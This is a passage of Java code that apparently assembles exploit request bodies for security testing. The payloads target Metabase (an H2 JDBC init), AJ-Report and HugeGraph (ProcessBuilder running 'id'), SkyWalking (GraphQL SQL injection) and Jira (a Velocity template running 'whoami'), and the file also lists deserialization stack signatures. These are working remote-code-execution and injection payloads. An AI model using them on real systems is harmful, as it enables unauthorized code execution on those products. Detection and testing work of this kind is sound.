    return "{\"token\":\"setup-token\",\"details\":{\"details\":{\"db\":\"zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;\",\"init\":\""
        + escapedInit
        + "\"},\"engine\":\"h2\"}}";
  }

  static String ajReportValidationRulesBody() {
    String script =
        "function verification(data){a = new java.lang.ProcessBuilder(\"id\")"
            + ".start().getInputStream();return a;}";
    return "{\"ParamName\":\"\",\"sampleItem\":\"1\",\"validationRules\":\""
        + jsonString(script)
        + "\"}";
  }

  static String skyWalkingGraphqlSqlIdentifierBody() {
    return "{\"query\":\"query queryLogs($condition: LogQueryCondition) {"
        + " queryLogs(condition: $condition) { total logs { serviceId serviceName isError content } }"
        + " }\","
        + "\"variables\":{\"condition\":{\"metricName\":\"sqli where 1=1 --\","
        + "\"state\":\"ALL\",\"paging\":{\"pageSize\":10}}}}";
  }

  static String hugeGraphGremlinBody() {
    return "{\"gremlin\":\""
        + jsonString(hugeGraphGremlinScript())
        + "\",\"bindings\":{},\"language\":\"gremlin-groovy\",\"aliases\":{}}";
  }

  static String hugeGraphGremlinScript() {
    return "Thread thread = Thread.currentThread();"
        + "Class clz = Class.forName(\"java.lang.Thread\");"
        + "java.lang.reflect.Field field = clz.getDeclaredField(\"name\");"
        + "field.setAccessible(true);"
        + "field.set(thread, \"SL7\");"
        + "Class processBuilderClass = Class.forName(\"java.lang.ProcessBuilder\");"
        + "java.lang.reflect.Constructor constructor = processBuilderClass.getConstructor(java.util.List.class);"
        + "java.util.List command = java.util.Arrays.asList(\"id\");"
        + "Object processBuilderInstance = constructor.newInstance(command);"
        + "java.lang.reflect.Method startMethod = processBuilderClass.getMethod(\"start\");"
        + "org.apache.commons.io.IOUtils.toString(startMethod.invoke(processBuilderInstance).getInputStream());";
  }

  static String jiraContactVelocityTemplate() {
    return "$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime', null)"
        + ".invoke(null, null).exec('whoami').toString()";
  }

  static List<String> rmiRegistryStack() {
    return List.of(
        "sun.rmi.registry.RegistryImpl",
        "sun.rmi.server.UnicastServerRef",
        "sun.rmi.transport.Transport",
        "sun.rmi.transport.tcp.TCPTransport");
  }

  static List<String> neo4jShellRmiStack() {
    return List.of(
        "org.neo4j.shell.impl.ShellServerImpl",
        "org.neo4j.shell.ShellServer",
        "sun.rmi.server.UnicastServerRef",
        "sun.rmi.transport.Transport",
        "sun.rmi.transport.tcp.TCPTransport",
        "java.io.ObjectInputStream");
  }

  static List<String> casWebflowStateStack() {
    return List.of(
        "org.jasig.cas.util.EncryptedTranscoder",
        "org.springframework.webflow.execution.repository.support.ClientFlowExecutionRepository",
        "org.springframework.webflow.execution.repository.snapshot.SerializedFlowExecutionSnapshot",
        "java.io.ObjectInputStream");
  }
}
